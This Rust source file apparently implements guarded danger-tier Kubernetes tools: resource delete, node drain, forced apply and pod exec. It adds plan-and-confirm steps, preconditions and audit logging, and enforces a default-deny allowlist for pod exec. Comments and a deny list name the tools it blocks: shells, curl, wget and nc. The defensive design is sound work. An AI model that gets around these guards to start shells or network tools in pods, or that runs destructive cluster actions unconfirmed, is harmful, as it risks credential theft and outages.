//! Danger tier: resource_delete, node_drain, pod_exec, apply_force. Each tool has a plan
//! step (guard chain, fresh read, preconditions, diff, blast radius) and an execute step
//! that takes a `Confirmed<Plan>` and uses only what the plan binds. The adapter runs
//! `plan`, then `tools::confirm`, then the execute step.

use std::time::Duration;

use k8s_openapi::api::{core::v1::Pod, policy::v1::PodDisruptionBudget};
use kube::{
    Api,
    api::{DeleteParams, ListParams, Patch, PatchParams, Preconditions},
};
use serde::{Deserialize, Serialize};
use serde_json::{Value, json};
use tokio::io::AsyncReadExt;

use super::{
    blast::selector_matches,
    write::{FIELD_MANAGER, conflict_if, gitops_owner, parse_manifest, rv_of, uid_of},
};
use crate::{
    Code, Confirmed, Core, CoreError, Plan, PlanTarget, Sensitive, Target, Tier, text::untrusted,
};

const EXEC_OUTPUT_BYTES: usize = 64 * 1024;
const EXEC_DEFAULT_SECS: u64 = 30;
const EXEC_MAX_SECS: u64 = 120;
const DRAIN_DEFAULT_SECS: u64 = 120;
const DRAIN_MAX_SECS: u64 = 600;
const EVICT_RETRY: Duration = Duration::from_secs(2);

/// One binary `pod_exec` may start and the only arguments it may get.
struct ExecSpec {
    bin: &'static str,
    /// Exact flag tokens, nothing else starting with `-` (no clusters like `-sSo`, no `--x=y`).
    flags: &'static [&'static str],
    /// Flags that take one number as the next element.
    valued: &'static [&'static str],
    /// Arguments that do not start with `-` (paths, host names).
    positionals: bool,
}

const fn spec(
    bin: &'static str,
    flags: &'static [&'static str],
    valued: &'static [&'static str],
    positionals: bool,
) -> ExecSpec {
    ExecSpec {
        bin,
        flags,
        valued,
        positionals,
    }
}

/// Default deny: a binary is listed with a closed set of flags or none. No curl, wget or nc (they
/// write files or call the API server with the pod's token), no shell, no interpreter.
const EXEC_SPECS: [ExecSpec; 21] = [
    spec("env", &[], &[], false),
    spec("printenv", &[], &[], false),
    spec(
        "ls",
        &["-l", "-a", "-h", "-1", "-la", "-al", "-lh", "-lah"],
        &[],
        true,
    ),
    spec("cat", &[], &[], true),
    spec("head", &[], &["-n", "-c"], true),
    spec("tail", &[], &["-n", "-c"], true),
    spec("wc", &["-l", "-w", "-c", "-m"], &[], true),
    spec("ps", &["-e", "-f", "-ef", "-a", "-x", "-u"], &[], true),
    spec("df", &["-h", "-k", "-P"], &[], true),
    spec("du", &["-h", "-s", "-sh", "-k"], &[], true),
    spec("free", &["-h", "-m", "-g", "-k"], &[], false),
    spec("id", &["-u", "-g", "-n"], &[], false),
    spec("whoami", &[], &[], false),
    spec("hostname", &[], &[], false),
    spec("uname", &["-a", "-s", "-r", "-m", "-n"], &[], false),
    spec("date", &["-u"], &[], false),
    spec("pwd", &[], &[], false),
    spec("nslookup", &[], &[], true),
    spec("getent", &[], &[], true),
    spec("dig", &[], &[], true),
    spec("ping", &["-n"], &["-c"], true),
];

const SHELLS: [&str; 10] = [
    "sh", "bash", "zsh", "dash", "ash", "ksh", "csh", "tcsh", "fish", "busybox",
];

/// Names of the binaries `pod_exec` may start.
pub fn exec_allowlist() -> Vec<&'static str> {
    EXEC_SPECS.iter().map(|s| s.bin).collect()
}

fn bad_arg(bin: &str, arg: &str, why: &str) -> CoreError {
    CoreError::denied(format!("{bin} {}: {why}", crate::scrub(arg))).hint(format!(
        "only these arguments are allowed for {bin}: {}",
        allowed_args(bin)
    ))
}

fn allowed_args(bin: &str) -> String {
    let Some(sp) = EXEC_SPECS.iter().find(|s| s.bin == bin) else {
        return String::new();
    };
    let mut parts: Vec<String> = sp.flags.iter().map(|f| (*f).to_owned()).collect();
    parts.extend(sp.valued.iter().map(|f| format!("{f} NUMBER")));
    if sp.positionals {
        parts.push("plain arguments that do not start with '-'".to_owned());
    }
    if parts.is_empty() {
        "none".to_owned()
    } else {
        parts.join(", ")
    }
}

/// Checks an exec argv: a non-empty array whose first element is an allowlisted bare name and
/// whose other elements are flags from that binary's closed set or plain arguments.
/// A joined string such as "ls -la" or a path such as "/bin/sh" is not on the list.
pub fn validate_argv(argv: &[String]) -> Result<(), CoreError> {
    let Some(bin) = argv.first() else {
        return Err(CoreError::invalid("argv is empty")
            .hint("pass the command as an array, for example [\"ls\", \"-la\", \"/etc\"]"));
    };
    if argv.len() > 32 || argv.iter().any(|a| a.len() > 4096 || a.contains('\0')) {
        return Err(CoreError::invalid(
            "argv has more than 32 elements, an element over 4096 bytes, or a NUL byte",
        ));
    }
    if SHELLS.contains(&bin.as_str()) {
        return Err(CoreError::denied("pod_exec never starts a shell")
            .hint("run one allowlisted binary with its arguments as separate array elements"));
    }
    let Some(sp) = EXEC_SPECS.iter().find(|s| s.bin == bin) else {
        return Err(CoreError::denied(format!(
            "'{}' is not an allowed binary: argv[0] must be a bare name from the allowlist",
            crate::scrub(bin)
        ))
        .hint(format!(
            "allowed: {}. Pass arguments as separate array elements, not one joined string",
            exec_allowlist().join(", ")
        )));
    };
    let mut args = argv[1..].iter();
    while let Some(a) = args.next() {
        if sp.valued.contains(&a.as_str()) {
            let ok = args.next().is_some_and(|n| {
                (1..=6).contains(&n.len()) && n.bytes().all(|b| b.is_ascii_digit())
            });
            if !ok {
                return Err(bad_arg(
                    bin,
                    a,
                    "this flag needs a number as the next element",
                ));
            }
        } else if a.starts_with('-') {
            if !sp.flags.contains(&a.as_str()) {
                return Err(bad_arg(bin, a, "this flag is not allowed"));
            }
        } else if !sp.positionals {
            return Err(bad_arg(bin, a, "this binary takes no arguments here"));
        }
    }
    Ok(())
}

fn api_version_of(plan: &Plan) -> String {
    if plan.group.is_empty() {
        plan.version.clone()
    } else {
        format!("{}/{}", plan.group, plan.version)
    }
}

impl Core {
    /// Audit line for a refusal that happened after planning (dialog declined, flag on prod, no dialog).
    pub fn audit_plan_failure(&self, tool: &str, plan: &Plan, e: &CoreError) {
        let outcome = super::write::outcome_of(e);
        self.audit(
            &crate::AuditEntry::new(tool, Tier::Danger, &plan.context, outcome)
                .object(plan.namespace.as_deref(), &plan.kind, &plan.name)
                .extra(json!({"plan_hash": plan.hash(), "code": e.code, "message": e.message})),
        );
    }

    /// The line that says a confirmed danger action is about to run; the outcome line follows.
    fn audit_started(&self, tool: &str, c: &Confirmed<Plan>) {
        let plan = c.plan();
        self.audit(
            &crate::AuditEntry::new(tool, Tier::Danger, &plan.context, "started")
                .object(plan.namespace.as_deref(), &plan.kind, &plan.name)
                .confirm(c.path())
                .extra(json!({"plan_hash": plan.hash()})),
        );
    }

    async fn plan_failed<T>(
        &self,
        tool: &str,
        context: Option<&str>,
        obj: (Option<&str>, &str, &str),
        r: Result<T, CoreError>,
    ) -> Result<T, CoreError> {
        if let Err(e) = &r {
            let _ = self
                .audited(
                    tool,
                    Tier::Danger,
                    context,
                    obj,
                    None,
                    Err::<(), _>(e.clone()),
                    |_| Value::Null,
                )
                .await;
        }
        r
    }

    /// Guard chain, fresh read, optional preconditions and the plan skeleton.
    #[allow(clippy::too_many_arguments)]
    async fn danger_base(
        &self,
        action: &str,
        context: Option<&str>,
        namespace: Option<&str>,
        api_version: Option<&str>,
        kind: &str,
        name: &str,
        expected: (Option<&str>, Option<&str>),
    ) -> Result<(Target, Value, Plan), CoreError> {
        let t = self
            .obj_target(Tier::Danger, context, namespace, api_version, kind, name)
            .await?;
        let live = self.require_live(&t).await?;
        conflict_if(&live, expected.0, expected.1, &t.label())?;
        let ar = &t.resolved.api_resource;
        let mut plan = Plan::new(
            &self.guard,
            PlanTarget {
                context: t.context().to_owned(),
                server: t.conn.server.clone(),
                group: ar.group.clone(),
                version: ar.version.clone(),
                kind: t.resolved.kind().to_owned(),
                namespace: t.namespace_str().map(str::to_owned),
                name: name.to_owned(),
                uid: uid_of(&live).map(str::to_owned),
                resource_version: rv_of(&live).map(str::to_owned),
            },
            action,
        );
        if let Some(o) = gitops_owner(&live) {
            plan = plan.with_warning(format!(
                "managed by {o}; the controller may undo or fight this change"
            ));
        }
        if plan.prod {
            plan = plan.with_warning("this is a PROD context");
        }
        Ok((t, live, plan))
    }

    /// Execute-step prologue: same server, guard again, fresh read, uid (and optionally
    /// resourceVersion) must still match the plan.
    async fn reconfirm(
        &self,
        c: &Confirmed<Plan>,
        check_rv: bool,
    ) -> Result<(Target, Value), CoreError> {
        let plan = c.plan();
        self.verify_server(plan).await?;
        let t = self
            .obj_target(
                Tier::Danger,
                Some(&plan.context),
                plan.namespace.as_deref(),
                Some(&api_version_of(plan)),
                &plan.kind,
                &plan.name,
            )
            .await?;
        let live = self.require_live(&t).await?;
        let rv = if check_rv {
            plan.resource_version.as_deref()
        } else {
            None
        };
        conflict_if(&live, plan.uid.as_deref(), rv, &t.label())?;
        Ok((t, live))
    }

    async fn finish<T>(
        &self,
        tool: &str,
        c: &Confirmed<Plan>,
        r: Result<T, CoreError>,
        extra: impl FnOnce(&T) -> Value,
    ) -> Result<T, CoreError> {
        let plan = c.plan();
        let hash = plan.hash();
        self.audited(
            tool,
            Tier::Danger,
            Some(&plan.context),
            (plan.namespace.as_deref(), &plan.kind, &plan.name),
            Some(c.path()),
            r,
            |v| {
                let mut e = extra(v);
                e["plan_hash"] = json!(hash);
                e
            },
        )
        .await
    }
}

// ---------------------------------------------------------------------------------------
// resource_delete
// ---------------------------------------------------------------------------------------

#[derive(Debug, Clone, Default, Deserialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct DeleteIn {
    /// Context; default is the pinned one.
    pub context: Option<String>,
    /// Namespace; default is the context's namespace.
    pub namespace: Option<String>,
    /// Kind or plural, e.g. "Deployment".
    pub kind: String,
    /// apiVersion to disambiguate, e.g. "apps/v1".
    pub api_version: Option<String>,
    /// Object name. Delete is by name only.
    pub name: String,
    /// Not supported: delete by selector is refused. List the objects and delete each by name.
    pub label_selector: Option<String>,
    /// Refuse with CONFLICT unless the object still has this uid.
    pub expected_uid: Option<String>,
    /// Refuse with CONFLICT unless the object still has this resourceVersion.
    pub expected_resource_version: Option<String>,
    /// Only for clients without a confirmation dialog, after the user approved the plan in chat. Never accepted on prod contexts.
    #[serde(default)]
    pub confirm: bool,
    /// With confirm=true: the `plan_hash` from the NEEDS_CONFIRMATION result of the same call. A missing or different hash does not confirm.
    pub plan_hash: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct DeleteOut {
    pub context: String,
    pub namespace: Option<String>,
    pub kind: String,
    pub name: String,
    /// "deleted", or "deleting" when finalizers keep the object until they finish.
    pub status: String,
    pub plan_hash: String,
    pub next: String,
}

impl Core {
    pub async fn resource_delete_plan(&self, p: &DeleteIn) -> Result<Plan, CoreError> {
        let r = self.resource_delete_plan_inner(p).await;
        self.plan_failed(
            "resource_delete",
            p.context.as_deref(),
            (p.namespace.as_deref(), &p.kind, &p.name),
            r,
        )
        .await
    }

    async fn resource_delete_plan_inner(&self, p: &DeleteIn) -> Result<Plan, CoreError> {
        if p.label_selector
            .as_deref()
            .is_some_and(|s| !s.trim().is_empty())
        {
            return Err(
                CoreError::invalid("delete by label selector is not supported").hint(
                    "resource_list with the selector shows the objects; delete each one by name",
                ),
            );
        }
        let (t, live, plan) = self
            .danger_base(
                "delete",
                p.context.as_deref(),
                p.namespace.as_deref(),
                p.api_version.as_deref(),
                &p.kind,
                &p.name,
                (
                    p.expected_uid.as_deref(),
                    p.expected_resource_version.as_deref(),
                ),
            )
            .await?;
        let blast = self.blast_radius(&t, &live).await;
        Ok(plan
            .with_blast_radius(blast)
            .with_params(json!({"propagation": "Background"})))
    }

    pub async fn resource_delete(&self, c: Confirmed<Plan>) -> Result<DeleteOut, CoreError> {
        self.audit_started("resource_delete", &c);
        let r = self.resource_delete_exec(&c).await;
        self.finish("resource_delete", &c, r, |o| json!({"status": o.status}))
            .await
    }

    async fn resource_delete_exec(&self, c: &Confirmed<Plan>) -> Result<DeleteOut, CoreError> {
        let plan = c.plan();
        let (t, _) = self.reconfirm(c, true).await?;
        let dp = DeleteParams::background().preconditions(Preconditions {
            uid: plan.uid.clone(),
            resource_version: plan.resource_version.clone(),
        });
        let res = t
            .api()
            .delete(&plan.name, &dp)
            .await
            .map_err(|e| CoreError::from_kube(e, &t.label()))?;
        let status = if res.is_left() { "deleting" } else { "deleted" };
        Ok(DeleteOut {
            context: plan.context.clone(),
            namespace: plan.namespace.clone(),
            kind: plan.kind.clone(),
            name: plan.name.clone(),
            status: status.to_owned(),
            plan_hash: plan.hash(),
            next: "resource_get confirms the object is gone".to_owned(),
        })
    }
}

// ---------------------------------------------------------------------------------------
// apply_force
// ---------------------------------------------------------------------------------------

#[derive(Debug, Clone, Default, Deserialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct ForceIn {
    /// Context; default is the pinned one.
    pub context: Option<String>,
    /// Namespace for the document when it names none; default is the context's namespace.
    pub namespace: Option<String>,
    /// Exactly one YAML or JSON document. Server-side apply with force=true takes over fields owned by other managers.
    pub manifest: String,
    /// Force even when Argo CD, Flux or Helm manages the object. Only on the user's explicit say-so.
    #[serde(default)]
    pub override_gitops: bool,
    /// Only for clients without a confirmation dialog, after the user approved the plan in chat. Never accepted on prod contexts.
    #[serde(default)]
    pub confirm: bool,
    /// With confirm=true: the `plan_hash` from the NEEDS_CONFIRMATION result of the same call. A missing or different hash does not confirm.
    pub plan_hash: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct ForceOut {
    pub context: String,
    pub namespace: Option<String>,
    pub kind: String,
    pub name: String,
    pub plan_hash: String,
    pub resource_version: Option<String>,
}

impl Core {
    pub async fn apply_force_plan(&self, p: &ForceIn) -> Result<Plan, CoreError> {
        let first = parse_manifest(&p.manifest)
            .ok()
            .and_then(|d| d.into_iter().next());
        let kind = first
            .as_ref()
            .and_then(|d| d["kind"].as_str())
            .unwrap_or("?")
            .to_owned();
        let name = first
            .as_ref()
            .and_then(|d| d["metadata"]["name"].as_str())
            .unwrap_or("?")
            .to_owned();
        let r = self.apply_force_plan_inner(p).await;
        self.plan_failed(
            "apply_force",
            p.context.as_deref(),
            (p.namespace.as_deref(), &kind, &name),
            r,
        )
        .await
    }

    async fn apply_force_plan_inner(&self, p: &ForceIn) -> Result<Plan, CoreError> {
        if parse_manifest(&p.manifest)?.len() != 1 {
            return Err(CoreError::invalid("apply_force takes exactly one document")
                .hint("call it once per object"));
        }
        let prepared = self
            .prepare_apply(
                Tier::Danger,
                p.context.as_deref(),
                p.namespace.as_deref(),
                &p.manifest,
                p.override_gitops,
                true,
            )
            .await?;
        let Some(it) = prepared.into_iter().next() else {
            return Err(CoreError::invalid("manifest has no documents"));
        };
        let t = &it.target;
        let ar = &t.resolved.api_resource;
        let mut plan = Plan::new(
            &self.guard,
            PlanTarget {
                context: t.context().to_owned(),
                server: t.conn.server.clone(),
                group: ar.group.clone(),
                version: ar.version.clone(),
                kind: t.resolved.kind().to_owned(),
                namespace: t.namespace_str().map(str::to_owned),
                name: t.name_str().unwrap_or_default().to_owned(),
                uid: it.live.as_ref().and_then(|l| uid_of(l)).map(str::to_owned),
                resource_version: it.live.as_ref().and_then(|l| rv_of(l)).map(str::to_owned),
            },
            "apply_force",
        )
        .with_diff(if it.diff.is_empty() {
            "no changes".to_owned()
        } else {
            it.diff.join("\n")
        })
        .with_params(json!({"manifest": it.doc}))
        .with_warning("force=true takes over fields owned by other field managers; their controllers may fight back");
        if let Some(w) = it.warning {
            plan = plan.with_warning(w);
        }
        if plan.prod {
            plan = plan.with_warning("this is a PROD context");
        }
        if let Some(live) = &it.live {
            plan = plan.with_blast_radius(self.blast_radius(t, live).await);
        }
        Ok(plan)
    }

    pub async fn apply_force(&self, c: Confirmed<Plan>) -> Result<ForceOut, CoreError> {
        self.audit_started("apply_force", &c);
        let r = self.apply_force_exec(&c).await;
        self.finish("apply_force", &c, r, |_| json!({})).await
    }

    async fn apply_force_exec(&self, c: &Confirmed<Plan>) -> Result<ForceOut, CoreError> {
        let plan = c.plan();
        self.verify_server(plan).await?;
        let t = self
            .obj_target(
                Tier::Danger,
                Some(&plan.context),
                plan.namespace.as_deref(),
                Some(&api_version_of(plan)),
                &plan.kind,
                &plan.name,
            )
            .await?;
        let live = self.read_live(&t).await?;
        match (&plan.uid, &live) {
            (Some(_), Some(l)) => conflict_if(
                l,
                plan.uid.as_deref(),
                plan.resource_version.as_deref(),
                &t.label(),
            )?,
            (None, None) => {}
            _ => {
                return Err(CoreError::new(
                    Code::Conflict,
                    format!("{} was created or deleted since the plan", t.label()),
                )
                .hint("plan again"));
            }
        }
        let mut doc = plan.params["manifest"].clone();
        if let (Some(rv), Some(Value::Object(m))) =
            (&plan.resource_version, doc.get_mut("metadata"))
        {
            // The resourceVersion in the body makes the apply fail if the object moved on.
            m.insert("resourceVersion".into(), json!(rv));
        }
        let res = t
            .api()
            .patch(
                &plan.name,
                &PatchParams::apply(FIELD_MANAGER).force(),
                &Patch::Apply(&doc),
            )
            .await
            .map_err(|e| CoreError::from_kube(e, &t.label()))?;
        Ok(ForceOut {
            context: plan.context.clone(),
            namespace: plan.namespace.clone(),
            kind: plan.kind.clone(),
            name: plan.name.clone(),
            plan_hash: plan.hash(),
            resource_version: res.metadata.resource_version,
        })
    }
}

// ---------------------------------------------------------------------------------------
// node_drain
// ---------------------------------------------------------------------------------------

#[derive(Debug, Clone, Default, Deserialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct DrainIn {
    /// Context; default is the pinned one.
    pub context: Option<String>,
    /// Node name.
    pub name: String,
    /// Longest wait for evictions in seconds; default 120, at most 600.
    pub timeout_seconds: Option<u64>,
    /// Refuse with CONFLICT unless the node still has this uid.
    pub expected_uid: Option<String>,
    /// Only for clients without a confirmation dialog, after the user approved the plan in chat. Never accepted on prod contexts.
    #[serde(default)]
    pub confirm: bool,
    /// With confirm=true: the `plan_hash` from the NEEDS_CONFIRMATION result of the same call. A missing or different hash does not confirm.
    pub plan_hash: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct DrainOut {
    pub context: String,
    pub node: String,
    pub cordoned: bool,
    /// Pods whose eviction the API server accepted (or that were already gone), as `namespace/name`.
    pub evicted: Vec<String>,
    /// Pods an eviction budget still blocked when the time ran out.
    pub blocked: Vec<String>,
    /// Pods whose eviction failed for another reason.
    pub failed: Vec<String>,
    /// Reasons for `blocked` and `failed`, as untrusted cluster data.
    pub problems: Option<String>,
    pub complete: bool,
    pub plan_hash: String,
    pub next: String,
}

fn pod_skip_reason(pod: &Pod) -> Option<&'static str> {
    let meta = &pod.metadata;
    if meta
        .owner_references
        .as_ref()
        .is_some_and(|o| o.iter().any(|r| r.kind == "DaemonSet"))
    {
        return Some("owned by a DaemonSet");
    }
    if meta
        .annotations
        .as_ref()
        .is_some_and(|a| a.contains_key("kubernetes.io/config.mirror"))
    {
        return Some("mirror pod");
    }
    match pod.status.as_ref().and_then(|s| s.phase.as_deref()) {
        Some("Succeeded" | "Failed") => Some("already terminated"),
        _ => None,
    }
}

/// Pages of 500 pods read for one drain plan, at most.
const DRAIN_MAX_PAGES: usize = 20;

impl Core {
    /// Every pod on the node, page by page. The bool is false (with a warning) when a page failed
    /// or the page limit was reached, so the caller can say the list is not complete.
    async fn node_pods(
        &self,
        client: &kube::Client,
        node: &str,
        warnings: &mut Vec<String>,
    ) -> Result<(Vec<Pod>, bool), CoreError> {
        let mut pods = vec![];
        let mut token: Option<String> = None;
        for page in 0..DRAIN_MAX_PAGES {
            let mut lp = ListParams::default()
                .fields(&format!("spec.nodeName={node}"))
                .limit(500);
            lp.continue_token = token.take();
            let list = match Api::<Pod>::all(client.clone()).list(&lp).await {
                Ok(l) => l,
                Err(e) if page == 0 => return Err(CoreError::from_kube(e, "Pod list")),
                Err(e) => {
                    warnings.push(format!(
                        "the pod list stopped after {} pods ({}): the plan is incomplete",
                        pods.len(),
                        CoreError::from_kube(e, "Pod list").message
                    ));
                    return Ok((pods, false));
                }
            };
            pods.extend(list.items);
            token = list.metadata.continue_.filter(|c| !c.is_empty());
            if token.is_none() {
                return Ok((pods, true));
            }
        }
        warnings.push(format!(
            "the node has more than {} pods; only the first {} are in the plan, so the drain is incomplete",
            DRAIN_MAX_PAGES * 500,
            pods.len()
        ));
        Ok((pods, false))
    }

    pub async fn node_drain_plan(&self, p: &DrainIn) -> Result<Plan, CoreError> {
        let r = self.node_drain_plan_inner(p).await;
        self.plan_failed(
            "node_drain",
            p.context.as_deref(),
            (None, "Node", &p.name),
            r,
        )
        .await
    }

    async fn node_drain_plan_inner(&self, p: &DrainIn) -> Result<Plan, CoreError> {
        let (t, live, plan) = self
            .danger_base(
                "drain",
                p.context.as_deref(),
                None,
                Some("v1"),
                "Node",
                &p.name,
                (p.expected_uid.as_deref(), None),
            )
            .await?;
        let client = t.conn.client();
        let mut warnings: Vec<String> = vec![];
        let (all_pods, pods_complete) = self.node_pods(&client, &p.name, &mut warnings).await?;
        let pdbs = match Api::<PodDisruptionBudget>::all(client)
            .list(&ListParams::default().limit(500))
            .await
        {
            Ok(l) => l.items,
            Err(e) => {
                warnings.push(format!(
                    "the PodDisruptionBudget list failed ({}): pods that a budget protects may be listed for eviction and the plan cannot show which evictions would block",
                    CoreError::from_kube(e, "PodDisruptionBudget list").message
                ));
                vec![]
            }
        };
        let (mut evict, mut skipped, mut blocking) = (vec![], vec![], vec![]);
        for pod in &all_pods {
            let (ns, name) = (
                pod.metadata.namespace.clone().unwrap_or_default(),
                pod.metadata.name.clone().unwrap_or_default(),
            );
            let label = format!("{ns}/{name}");
            if let Some(why) = pod_skip_reason(pod) {
                skipped.push(json!({"pod": label, "reason": why}));
                continue;
            }
            if self
                .guard
                .check_target(t.context(), &ns, "", "Pod", &name, Tier::Danger)
                .is_err()
            {
                skipped.push(json!({"pod": label, "reason": "denied by policy (for example the built-in kube-system deny)"}));
                continue;
            }
            let labels = pod.metadata.labels.clone().unwrap_or_default();
            for b in &pdbs {
                let hit = b.metadata.namespace.as_deref() == Some(ns.as_str())
                    && b.spec
                        .as_ref()
                        .and_then(|s| s.selector.as_ref())
                        .is_some_and(|s| selector_matches(s, &labels));
                if hit
                    && b.status
                        .as_ref()
                        .is_none_or(|s| s.disruptions_allowed.unwrap_or(0) == 0)
                {
                    let entry = json!({"pdb": format!("{ns}/{}", b.metadata.name.clone().unwrap_or_default()), "blocks": label});
                    blocking.push(entry);
                }
            }
            evict.push(json!({"namespace": ns, "name": name, "uid": pod.metadata.uid}));
        }
        let mut blast = self.blast_radius(&t, &live).await;
        blast["pods_to_evict"] = json!(
            evict
                .iter()
                .map(|e| format!(
                    "{}/{}",
                    e["namespace"].as_str().unwrap_or(""),
                    e["name"].as_str().unwrap_or("")
                ))
                .collect::<Vec<_>>()
        );
        blast["pods_skipped"] = json!(skipped);
        blast["pdbs_that_would_block"] = json!(blocking);
        let secs = p
            .timeout_seconds
            .unwrap_or(DRAIN_DEFAULT_SECS)
            .clamp(1, DRAIN_MAX_SECS);
        let mut plan = plan.with_blast_radius(blast).with_params(
            json!({"timeout_seconds": secs, "evict": evict, "pods_complete": pods_complete}),
        );
        for w in warnings {
            plan = plan.with_warning(w);
        }
        if live.pointer("/spec/unschedulable").and_then(Value::as_bool) == Some(true) {
            plan = plan.with_warning("the node is already cordoned");
        }
        if !blocking.is_empty() {
            plan = plan.with_warning("some evictions are blocked by PodDisruptionBudgets and may not finish before the timeout");
        }
        Ok(plan)
    }

    pub async fn node_drain(&self, c: Confirmed<Plan>) -> Result<DrainOut, CoreError> {
        self.audit_started("node_drain", &c);
        let r = self.node_drain_exec(&c).await;
        self.finish("node_drain", &c, r, |o| {
            json!({"evicted": o.evicted.len(), "blocked": o.blocked.len(), "failed": o.failed.len()})
        })
        .await
    }

    async fn node_drain_exec(&self, c: &Confirmed<Plan>) -> Result<DrainOut, CoreError> {
        let plan = c.plan();
        // A node's resourceVersion moves with every heartbeat, so only the uid is bound.
        let (t, _) = self.reconfirm(c, false).await?;
        let client = t.conn.client();
        let secs = plan.params["timeout_seconds"]
            .as_u64()
            .unwrap_or(DRAIN_DEFAULT_SECS);
        let deadline = tokio::time::Instant::now() + Duration::from_secs(secs);
        t.api()
            .patch(
                &plan.name,
                &PatchParams::default(),
                &Patch::Merge(json!({"spec": {"unschedulable": true}})),
            )
            .await
            .map_err(|e| CoreError::from_kube(e, &t.label()))?;

        let items: Vec<(String, String, Option<String>)> = plan.params["evict"]
            .as_array()
            .into_iter()
            .flatten()
            .filter_map(|e| {
                Some((
                    e["namespace"].as_str()?.to_owned(),
                    e["name"].as_str()?.to_owned(),
                    e["uid"].as_str().map(str::to_owned),
                ))
            })
            .collect();
        let runs = items.iter().map(|(ns, name, uid)| {
            let client = client.clone();
            let guarded = self
                .guard
                .check_target(&plan.context, ns, "", "Pod", name, Tier::Danger);
            async move {
                let label = format!("{ns}/{name}");
                if let Err(e) = guarded {
                    return (label, Outcome::Failed(e.message));
                }
                let body = json!({
                    "apiVersion": "policy/v1",
                    "kind": "Eviction",
                    "metadata": {"name": name, "namespace": ns},
                    "deleteOptions": {"preconditions": {"uid": uid}},
                });
                loop {
                    match evict(&client, ns, name, &body).await {
                        Ok(_) => return (label, Outcome::Evicted),
                        Err(kube::Error::Api(s)) if s.code == 404 => {
                            return (label, Outcome::Evicted);
                        }
                        Err(kube::Error::Api(s)) if s.code == 429 => {
                            if tokio::time::Instant::now() + EVICT_RETRY >= deadline {
                                return (label, Outcome::Blocked(s.message));
                            }
                            tokio::time::sleep(EVICT_RETRY).await;
                        }
                        Err(e) => {
                            return (
                                label,
                                Outcome::Failed(CoreError::from_kube(e, "Pod eviction").message),
                            );
                        }
                    }
                }
            }
        });
        let results = futures_util::future::join_all(runs).await;
        let (mut evicted, mut blocked, mut failed, mut problems) = (vec![], vec![], vec![], vec![]);
        for (label, o) in results {
            match o {
                Outcome::Evicted => evicted.push(label),
                Outcome::Blocked(m) => {
                    problems.push(format!("{label}: {}", self.redactor.text(&m)));
                    blocked.push(label);
                }
                Outcome::Failed(m) => {
                    problems.push(format!("{label}: {}", self.redactor.text(&m)));
                    failed.push(label);
                }
            }
        }
        // A pod list that was cut short means pods may remain on the node.
        let pods_complete = plan.params["pods_complete"].as_bool().unwrap_or(false);
        let complete = blocked.is_empty() && failed.is_empty() && pods_complete;
        Ok(DrainOut {
            context: plan.context.clone(),
            node: plan.name.clone(),
            cordoned: true,
            evicted,
            blocked,
            failed,
            problems: (!problems.is_empty())
                .then(|| untrusted(&format!("node_drain {}", plan.name), &problems.join("\n"))),
            complete,
            plan_hash: plan.hash(),
            next: if complete {
                "the node is cordoned and empty of evictable pods; uncordon with resource_patch (spec.unschedulable=false) when done".to_owned()
            } else if !pods_complete {
                "the pod list of the plan was incomplete, so pods may remain; the node stays cordoned; plan again and call node_drain again".to_owned()
            } else {
                "the node stays cordoned; fix the blocking PodDisruptionBudgets or pods and call node_drain again".to_owned()
            },
        })
    }
}

/// Eviction request with the body the API expects. kube 5.0's `Api::evict` sends the
/// options as `delete_options`, which the API server ignores, so a uid precondition would be lost.
async fn evict(client: &kube::Client, ns: &str, name: &str, body: &Value) -> kube::Result<Value> {
    let req = http::Request::builder()
        .method(http::Method::POST)
        .uri(format!("/api/v1/namespaces/{ns}/pods/{name}/eviction"))
        .header(http::header::CONTENT_TYPE, "application/json")
        .body(body.to_string().into_bytes())
        .map_err(kube::Error::HttpError)?;
    client.request::<Value>(req).await
}

enum Outcome {
    Evicted,
    Blocked(String),
    Failed(String),
}

// ---------------------------------------------------------------------------------------
// pod_exec
// ---------------------------------------------------------------------------------------

#[derive(Debug, Clone, Default, Deserialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct ExecIn {
    /// Context; default is the pinned one.
    pub context: Option<String>,
    /// Namespace; default is the context's namespace.
    pub namespace: Option<String>,
    /// Pod name.
    pub name: String,
    /// Container; may be left out when the pod has one.
    pub container: Option<String>,
    /// The command as an array, never a shell line. argv[0] is a bare binary name from a fixed
    /// allowlist of read-only diagnostic tools (env, printenv, ls, cat, head, tail, wc, ps, df, du, free, id,
    /// whoami, hostname, uname, date, pwd, nslookup, getent, dig, ping), each with a closed set of flags
    /// (env and printenv take none). No shell, no curl, wget or nc.
    pub argv: Vec<String>,
    /// Time limit in seconds; default 30, at most 120.
    pub timeout_seconds: Option<u64>,
    /// Refuse with CONFLICT unless the pod still has this uid.
    pub expected_uid: Option<String>,
    /// Only for clients without a confirmation dialog, after the user approved the plan in chat. Never accepted on prod contexts.
    #[serde(default)]
    pub confirm: bool,
    /// With confirm=true: the `plan_hash` from the NEEDS_CONFIRMATION result of the same call. A missing or different hash does not confirm.
    pub plan_hash: Option<String>,
}

#[derive(Debug, Clone, Serialize)]
#[cfg_attr(feature = "schema", derive(schemars::JsonSchema))]
pub struct ExecOut {
    pub context: String,
    pub namespace: Option<String>,
    pub pod: String,
    pub argv: Vec<String>,
    pub exit_code: Option<i32>,
    pub timed_out: bool,
    /// Standard output, redacted and wrapped as untrusted cluster data.
    pub stdout: String,
    /// Standard error, redacted and wrapped as untrusted cluster data.
    pub stderr: String,
    pub truncated: bool,
    pub plan_hash: String,
}

/// Chars of text per stream so that stdout and stderr together, envelopes included, stay within `max_output`.
pub(crate) fn exec_stream_budget(max_output: usize) -> usize {
    max_output.saturating_sub(2 * 400) / 2
}

fn exit_code(s: &k8s_openapi::apimachinery::pkg::apis::meta::v1::Status) -> Option<i32> {
    if s.status.as_deref() == Some("Success") {
        return Some(0);
    }
    s.details
        .as_ref()?
        .causes
        .as_ref()?
        .iter()
        .find(|c| c.reason.as_deref() == Some("ExitCode"))
        .and_then(|c| c.message.as_deref())
        .and_then(|m| m.parse().ok())
}

